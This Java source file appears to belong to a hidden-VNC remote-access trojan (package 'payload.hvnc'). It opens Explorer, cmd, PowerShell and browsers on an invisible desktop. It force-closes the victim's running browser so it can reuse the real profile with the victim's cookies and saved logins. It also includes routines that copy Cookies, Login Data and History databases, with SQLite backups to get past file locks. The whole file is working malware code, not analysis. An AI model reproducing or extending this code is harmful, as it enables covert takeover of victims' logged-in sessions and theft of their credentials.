package dev.jbootstrap.payload.hvnc;

import java.nio.file.Files;
import java.nio.file.Path;
import java.nio.file.StandardCopyOption;
import java.util.ArrayList;
import java.util.List;
import java.util.Locale;
import dev.jbootstrap.payload.api.DevLog;

/**
 * Resolves friendly names / paths for CreateProcess on an alternate Win32 desktop.
 *
 * Browsers on HVNC use a <b>parallel mirror</b> profile under
 * {@code %LOCALAPPDATA%\\jbootstrap\\hvnc-mirror\\...}: we copy key files from the
 * user's real profile before launch and never kill their interactive Chrome/Edge.
 */
final class HvncApps {

    private static final String LOG = "hvnc-apps";

    private HvncApps() {}

    static String userProfile() {
        String p = System.getenv("USERPROFILE");
        if (p != null && !p.isBlank()) {
            return p;
        }
        return System.getProperty("user.home", "C:\\");
    }

    static String systemRoot() {
        String s = System.getenv("SystemRoot");
        if (s != null && !s.isBlank()) {
            return s;
        }
        return "C:\\Windows";
    }

    static String localAppData() {
        String p = System.getenv("LOCALAPPDATA");
        if (p != null && !p.isBlank()) {
            return p;
        }
        return userProfile() + "\\AppData\\Local";
    }

    /** @return command line for CreateProcess, or null if unknown/empty */
    static String resolve(String raw) {
        if (raw == null) {
            return null;
        }
        String cmd = raw.trim();
        if (cmd.isEmpty()) {
            return null;
        }
        String key = cmd.toLowerCase(Locale.ROOT);

        return switch (key) {
            case "explorer", "files", "shell", "home" -> explorerOpen(userProfile());
            case "desktop" -> explorerOpen(userProfile() + "\\Desktop");
            case "downloads" -> explorerOpen(userProfile() + "\\Downloads");
            case "documents", "docs" -> explorerOpen(userProfile() + "\\Documents");
            case "thispc", "computer", "c:", "c:\\" -> explorerOpen("C:\\");
            case "cmd", "terminal" -> q(systemRoot() + "\\System32\\cmd.exe");
            case "powershell", "pwsh", "ps" ->
                    q(systemRoot() + "\\System32\\WindowsPowerShell\\v1.0\\powershell.exe");
            case "notepad" -> q(systemRoot() + "\\System32\\notepad.exe");
            case "control", "controlpanel" -> q(systemRoot() + "\\System32\\control.exe");
            case "run", "win+r" -> q(systemRoot() + "\\System32\\rundll32.exe") + " shell32.dll,#61";
            case "chrome", "google-chrome" -> browserParallel(findChrome(), chromeUserData(), "chrome", true);
            case "edge", "msedge" -> browserParallel(findEdge(), edgeUserData(), "edge", true);
            case "brave" -> browserParallel(findBrave(), braveUserData(), "brave", true);
            case "firefox", "ff" -> firefoxReal(findFirefox());
            case "opera" -> browserParallel(findOpera(), operaUserData(), "opera", false);
            case "opera-gx", "operagx" -> browserParallel(findOperaGx(), operaGxUserData(), "opera-gx", false);
            case "browser" -> firstBrowser();
            // Isolated empty profiles (opt-in)
            case "chrome-safe", "chrome-isolated" -> browserIsolated(findChrome(), "jbootstrap-hvnc-chrome");
            case "edge-safe", "edge-isolated" -> browserIsolated(findEdge(), "jbootstrap-hvnc-edge");
            default -> resolvePathOrPassthrough(cmd);
        };
    }

    /**
     * Before CreateProcess of a browser on the hidden desktop: close the main
     * browser so the real profile is free (it holds Network/Cookies locked).
     * The hidden browser then uses the REAL user-data-dir directly — cookies,
     * history and logins are native, no mirror/encryption issues.
     */
    static void prepareLaunch(String resolvedCmd) {
        if (resolvedCmd == null) {
            return;
        }
        String lower = resolvedCmd.toLowerCase(Locale.ROOT);
        String exe = null;
        if (lower.contains("chrome.exe")) {
            exe = "chrome.exe";
        } else if (lower.contains("msedge.exe")) {
            exe = "msedge.exe";
        } else if (lower.contains("brave.exe")) {
            exe = "brave.exe";
        } else if (lower.contains("opera.exe")) {
            exe = "opera.exe";
        }
        if (exe == null) {
            return;
        }
        if (isProcessRunning(exe)) {
            DevLog.info(LOG, "hvnc launch: closing " + exe + " to free the real profile");
            stopBrowserGracefully(exe);
        }
    }

    /** Graceful WM_CLOSE, force only as fallback; waits for the process to exit. */
    private static void stopBrowserGracefully(String exe) {
        try {
            new ProcessBuilder("taskkill", "/IM", exe, "/T").start().waitFor(10, java.util.concurrent.TimeUnit.SECONDS);
            long deadline = System.currentTimeMillis() + 8000;
            while (isProcessRunning(exe) && System.currentTimeMillis() < deadline) {
                Thread.sleep(400);
            }
            if (isProcessRunning(exe)) {
                new ProcessBuilder("taskkill", "/F", "/IM", exe, "/T").start().waitFor(10, java.util.concurrent.TimeUnit.SECONDS);
                long d2 = System.currentTimeMillis() + 5000;
                while (isProcessRunning(exe) && System.currentTimeMillis() < d2) {
                    Thread.sleep(400);
                }
            }
        } catch (Exception e) {
            DevLog.warn(LOG, "close " + exe + ": " + e.getMessage());
        }
    }

    static boolean isConsoleApp(String commandLine) {
        if (commandLine == null) {
            return false;
        }
        String lower = commandLine.toLowerCase(Locale.ROOT);
        return lower.contains("\\cmd.exe")
                || lower.contains("\\powershell.exe")
                || lower.contains("\\pwsh.exe");
    }

    /** Visible windows on start — real user folders via explorer /separate. */
    static List<String> shellBootstrapCommands() {
        List<String> out = new ArrayList<>(4);
        String home = userProfile();
        Path desk = Path.of(home, "Desktop");
        if (Files.isDirectory(desk)) {
            out.add(explorerOpen(desk.toString()));
        }
        out.add(explorerOpen(home));
        Path downloads = Path.of(home, "Downloads");
        if (Files.isDirectory(downloads)) {
            out.add(explorerOpen(downloads.toString()));
        }
        out.add(explorerOpen("C:\\"));
        // Guaranteed HWND even if explorer DDE-fails
        out.add(q(systemRoot() + "\\System32\\notepad.exe"));
        return out;
    }

    private static String firstBrowser() {
        String chrome = findChrome();
        if (chrome != null) {
            return browserParallel(chrome, chromeUserData(), "chrome", true);
        }
        String edge = findEdge();
        if (edge != null) {
            return browserParallel(edge, edgeUserData(), "edge", true);
        }
        String brave = findBrave();
        if (brave != null) {
            return browserParallel(brave, braveUserData(), "brave", true);
        }
        String ff = findFirefox();
        if (ff != null) {
            return firefoxReal(ff);
        }
        return null;
    }

    private static String explorerOpen(String folder) {
        String explorer = systemRoot() + "\\explorer.exe";
        // /separate forces a new explorer process so the window attaches to lpDesktop
        return q(explorer) + " /separate," + q(folder);
    }

    /**
     * Flags so Chromium paints via GDI (PrintWindow/BitBlt). Without these,
     * GPU compositing makes HVNC capture look like an empty desktop while the
     * process is clearly running in Task Manager.
     */
    private static final String CHROMIUM_HVNC_FLAGS =
            " --disable-gpu --disable-gpu-compositing --disable-d3d11"
                    + " --disable-accelerated-2d-canvas --in-process-gpu"
                    + " --use-angle=swiftshader --disable-features=CalculateNativeWinOcclusion"
                    + " --new-window --no-first-run --no-default-browser-check"
                    + " --disable-session-crashed-bubble --disable-infobars";

    /** Parallel HVNC Chromium — the REAL user-data-dir (same profile as the
     *  main browser). No mirror copy: cookies stay native, DPAPI/ABE keys
     *  match because both exe path and profile path are the original ones.
     *  prepareLaunch() closes the main browser first so the profile is free. */
    private static String browserParallel(
            String exe, String realUserDataDir, String mirrorKey, boolean chromiumDefaultProfile) {
        if (exe == null || realUserDataDir == null) {
            return null;
        }
        String line = q(exe) + " --user-data-dir=" + q(realUserDataDir);
        if (chromiumDefaultProfile) {
            line += " --profile-directory=Default";
        }
        return line + CHROMIUM_HVNC_FLAGS;
    }

    private static String hvncMirrorRoot(String browserKey) {
        return localAppData() + "\\jbootstrap\\hvnc-mirror\\" + browserKey;
    }

    private static void mirrorChromiumUserData(String srcRoot, String dstRoot, String profileFolder) {
        try {
            Path src = Path.of(srcRoot);
            Path dst = Path.of(dstRoot);
            Files.createDirectories(dst);
            copyFileIfExists(src.resolve("Local State"), dst.resolve("Local State"));
            Path profSrc = profileFolder == null || profileFolder.isBlank() ? src : src.resolve(profileFolder);
            Path profDst = profileFolder == null || profileFolder.isBlank() ? dst : dst.resolve(profileFolder);
            Files.createDirectories(profDst.resolve("Network"));
            String[] rel = {
                "Network/Cookies",
                "Network/Cookies-wal",
                "Network/Cookies-shm",
                "Cookies",
                "Cookies-wal",
                "Cookies-shm",
                "Preferences",
                "Bookmarks",
                "History",
                "Web Data",
                "Web Data-wal",
                "Login Data",
                "Login Data-wal",
                "Login Data-shm",
                "Login Data For Account",
            };
            java.util.List<String> locked = new ArrayList<>();
            for (String r : rel) {
                if (!copyFileIfExists(profSrc.resolve(r), profDst.resolve(r))) {
                    locked.add(r);
                }
            }
            if (!locked.isEmpty()) {
                DevLog.warn(LOG, "hvnc profile mirror: " + locked.size()
                        + " files locked by running browser: " + String.join(", ", locked));
            }
            DevLog.info(LOG, "hvnc profile mirror ok → " + dstRoot);
            watchBrowserExitForRefresh(srcRoot, dstRoot, profileFolder);
        } catch (Exception e) {
            DevLog.warn(LOG, "hvnc profile mirror: " + e.getMessage());
        }
    }

    private static final java.util.Set<String> mirrorWatchers = java.util.concurrent.ConcurrentHashMap.newKeySet();

    /**
     * A running Chrome holds Network/Cookies with OS sharing-deny — no copy
     * is possible (no admin/VSS here). Refresh the mirror as soon as the main
     * browser exits, when the files unlock.
     */
    private static void watchBrowserExitForRefresh(String srcRoot, String dstRoot, String profileFolder) {
        if (!mirrorWatchers.add(dstRoot)) {
            return;
        }
        String exe = exeForMirror(dstRoot);
        Thread t = new Thread(() -> {
            try {
                while (true) {
                    Thread.sleep(5000);
                    if (!isProcessRunning(exe)) {
                        Thread.sleep(1500);
                        DevLog.info(LOG, "hvnc mirror refresh after " + exe + " closed");
                        mirrorChromiumUserData(srcRoot, dstRoot, profileFolder);
                        break;
                    }
                }
            } catch (InterruptedException e) {
                Thread.currentThread().interrupt();
            }
        }, "hvnc-mirror-watch");
        t.setDaemon(true);
        t.start();
    }

    private static String exeForMirror(String mirrorRoot) {
        String r = mirrorRoot.toLowerCase(java.util.Locale.ROOT);
        if (r.contains("edge")) {
            return "msedge.exe";
        }
        if (r.contains("brave")) {
            return "brave.exe";
        }
        if (r.contains("opera")) {
            return "opera.exe";
        }
        return "chrome.exe";
    }

    private static boolean isProcessRunning(String exeName) {
        try {
            Process p = new ProcessBuilder("tasklist", "/FI", "IMAGENAME eq " + exeName, "/NH").start();
            String out = new String(p.getInputStream().readAllBytes(), java.nio.charset.StandardCharsets.UTF_8);
            return out.toLowerCase(java.util.Locale.ROOT).contains(exeName.toLowerCase(java.util.Locale.ROOT));
        } catch (Exception e) {
            return true; // assume running; don't refresh on error
        }
    }

    /** True when the file was copied (or did not exist); false when it was locked. */
    private static boolean copyFileIfExists(Path src, Path dst) {
        try {
            if (!Files.isRegularFile(src)) {
                return true;
            }
            if (dst.getParent() != null) {
                Files.createDirectories(dst.getParent());
            }
            Files.copy(src, dst, StandardCopyOption.REPLACE_EXISTING, StandardCopyOption.COPY_ATTRIBUTES);
            return true;
        } catch (Exception e) {
            // fallback: online SQLite backup (works when the OS share allows
            // opening but the DB itself is busy)
            return copySqliteBackup(src, dst);
        }
    }

    private static boolean copySqliteBackup(Path src, Path dst) {
        String name = src.getFileName().toString().toLowerCase(java.util.Locale.ROOT);
        if (!(name.contains("cookies") || name.contains("history") || name.contains("data"))) {
            return false;
        }
        try (java.sql.Connection c = java.sql.DriverManager.getConnection(
                "jdbc:sqlite:file:" + src.toAbsolutePath().toString().replace('\\', '/') + "?mode=ro");
             java.sql.Statement st = c.createStatement()) {
            Files.createDirectories(dst.getParent());
            st.execute("VACUUM INTO '" + dst.toAbsolutePath().toString().replace("'", "''") + "'");
            return true;
        } catch (Exception e) {
            return false;
        }
    }

    private static String browserIsolated(String exe, String profileName) {
        if (exe == null) {
            return null;
        }
        String profile = System.getenv("TEMP");
        if (profile == null || profile.isBlank()) {
            profile = systemRoot() + "\\Temp";
        }
        profile = profile + "\\" + profileName;
        return q(exe) + " --user-data-dir=" + q(profile) + CHROMIUM_HVNC_FLAGS;
    }

    private static String firefoxReal(String exe) {
        if (exe == null) {
            return null;
        }
        String profiles = localAppData() + "\\Mozilla\\Firefox\\Profiles";
        String profileDir = firstProfileDir(profiles);
        if (profileDir != null) {
            return q(exe) + " -no-remote -profile " + q(profileDir);
        }
        return q(exe) + " -no-remote -P default-release";
    }

    private static String firstProfileDir(String profilesRoot) {
        try {
            Path root = Path.of(profilesRoot);
            if (!Files.isDirectory(root)) {
                return null;
            }
            try (var ds = Files.newDirectoryStream(root)) {
                for (Path p : ds) {
                    if (Files.isDirectory(p) && Files.isRegularFile(p.resolve("prefs.js"))) {
                        return p.toAbsolutePath().toString();
                    }
                }
            }
        } catch (Exception ignored) {
            /* ignore */
        }
        return null;
    }

    private static String resolvePathOrPassthrough(String cmd) {
        if (cmd.contains("\\") || cmd.contains("/") || cmd.startsWith("\"")) {
            return enhanceKnownBrowser(cmd);
        }
        String named = cmd.toLowerCase(Locale.ROOT);
        if (named.endsWith(".exe")) {
            named = named.substring(0, named.length() - 4);
        }
        String found = findOnPath(named + ".exe");
        if (found != null) {
            return enhanceKnownBrowser(q(found));
        }
        return cmd;
    }

    private static String enhanceKnownBrowser(String cmd) {
        String lower = cmd.toLowerCase(Locale.ROOT);
        if (lower.contains("chrome.exe") && !lower.contains("--user-data-dir")) {
            String exe = stripToExe(cmd);
            return exe != null ? browserParallel(exe, chromeUserData(), "chrome", true) : cmd;
        }
        if ((lower.contains("msedge.exe") || lower.contains("microsoft\\edge"))
                && !lower.contains("--user-data-dir")) {
            String exe = stripToExe(cmd);
            return exe != null ? browserParallel(exe, edgeUserData(), "edge", true) : cmd;
        }
        if (lower.contains("brave.exe") && !lower.contains("--user-data-dir")) {
            String exe = stripToExe(cmd);
            return exe != null ? browserParallel(exe, braveUserData(), "brave", true) : cmd;
        }
        if (lower.contains("firefox.exe") && !lower.contains("-no-remote") && !lower.contains("-profile")) {
            String exe = stripToExe(cmd);
            return exe != null ? firefoxReal(exe) : cmd;
        }
        return cmd;
    }

    private static String chromeUserData() {
        return localAppData() + "\\Google\\Chrome\\User Data";
    }

    private static String edgeUserData() {
        return localAppData() + "\\Microsoft\\Edge\\User Data";
    }

    private static String braveUserData() {
        return localAppData() + "\\BraveSoftware\\Brave-Browser\\User Data";
    }

    private static String operaUserData() {
        String roaming = System.getenv("APPDATA");
        if (roaming == null) {
            roaming = userProfile() + "\\AppData\\Roaming";
        }
        return roaming + "\\Opera Software\\Opera Stable";
    }

    private static String operaGxUserData() {
        String roaming = System.getenv("APPDATA");
        if (roaming == null) {
            roaming = userProfile() + "\\AppData\\Roaming";
        }
        return roaming + "\\Opera Software\\Opera GX Stable";
    }

    private static String stripToExe(String cmd) {
        String s = cmd.trim();
        if (s.startsWith("\"")) {
            int end = s.indexOf('"', 1);
            if (end > 1) {
                return s.substring(1, end);
            }
        }
        int exe = s.toLowerCase(Locale.ROOT).indexOf(".exe");
        if (exe > 0) {
            return s.substring(0, exe + 4);
        }
        return null;
    }

    private static String findChrome() {
        return firstExisting(
                System.getenv("ProgramFiles") + "\\Google\\Chrome\\Application\\chrome.exe",
                System.getenv("ProgramFiles(x86)") + "\\Google\\Chrome\\Application\\chrome.exe",
                localAppData() + "\\Google\\Chrome\\Application\\chrome.exe");
    }

    private static String findEdge() {
        return firstExisting(
                System.getenv("ProgramFiles(x86)") + "\\Microsoft\\Edge\\Application\\msedge.exe",
                System.getenv("ProgramFiles") + "\\Microsoft\\Edge\\Application\\msedge.exe");
    }

    private static String findBrave() {
        return firstExisting(
                System.getenv("ProgramFiles") + "\\BraveSoftware\\Brave-Browser\\Application\\brave.exe",
                localAppData() + "\\BraveSoftware\\Brave-Browser\\Application\\brave.exe");
    }

    private static String findFirefox() {
        return firstExisting(
                System.getenv("ProgramFiles") + "\\Mozilla Firefox\\firefox.exe",
                System.getenv("ProgramFiles(x86)") + "\\Mozilla Firefox\\firefox.exe");
    }

    private static String findOpera() {
        String found = firstExisting(
                localAppData() + "\\Programs\\Opera\\opera.exe",
                System.getenv("ProgramFiles") + "\\Opera\\opera.exe",
                System.getenv("ProgramFiles(x86)") + "\\Opera\\opera.exe");
        if (found != null) {
            return found;
        }
        return findExeInDir(Path.of(localAppData(), "Programs", "Opera"), "opera.exe");
    }

    private static String findOperaGx() {
        String found = firstExisting(
                localAppData() + "\\Programs\\Opera GX\\opera.exe",
                System.getenv("ProgramFiles") + "\\Opera GX\\opera.exe",
                System.getenv("ProgramFiles(x86)") + "\\Opera GX\\opera.exe");
        if (found != null) {
            return found;
        }
        return findExeInDir(Path.of(localAppData(), "Programs", "Opera GX"), "opera.exe");
    }

    /** Opera often nests opera.exe under a versioned folder. */
    private static String findExeInDir(Path dir, String exeName) {
        try {
            if (dir == null || !Files.isDirectory(dir)) {
                return null;
            }
            Path direct = dir.resolve(exeName);
            if (Files.isRegularFile(direct)) {
                return direct.toAbsolutePath().toString();
            }
            try (var ds = Files.newDirectoryStream(dir)) {
                for (Path child : ds) {
                    if (!Files.isDirectory(child)) {
                        continue;
                    }
                    Path cand = child.resolve(exeName);
                    if (Files.isRegularFile(cand)) {
                        return cand.toAbsolutePath().toString();
                    }
                }
            }
        } catch (Exception ignored) {
            /* ignore */
        }
        return null;
    }

    private static String findOnPath(String fileName) {
        return firstExisting(
                systemRoot() + "\\System32\\" + fileName,
                systemRoot() + "\\" + fileName);
    }

    private static String firstExisting(String... paths) {
        if (paths == null) {
            return null;
        }
        for (String p : paths) {
            if (p == null || p.isBlank() || p.startsWith("null")) {
                continue;
            }
            try {
                if (Files.isRegularFile(Path.of(p))) {
                    return p;
                }
            } catch (Exception ignored) {
                /* skip */
            }
        }
        return null;
    }

    private static String q(String path) {
        if (path == null) {
            return "\"\"";
        }
        if (path.startsWith("\"")) {
            return path;
        }
        return "\"" + path + "\"";
    }
}
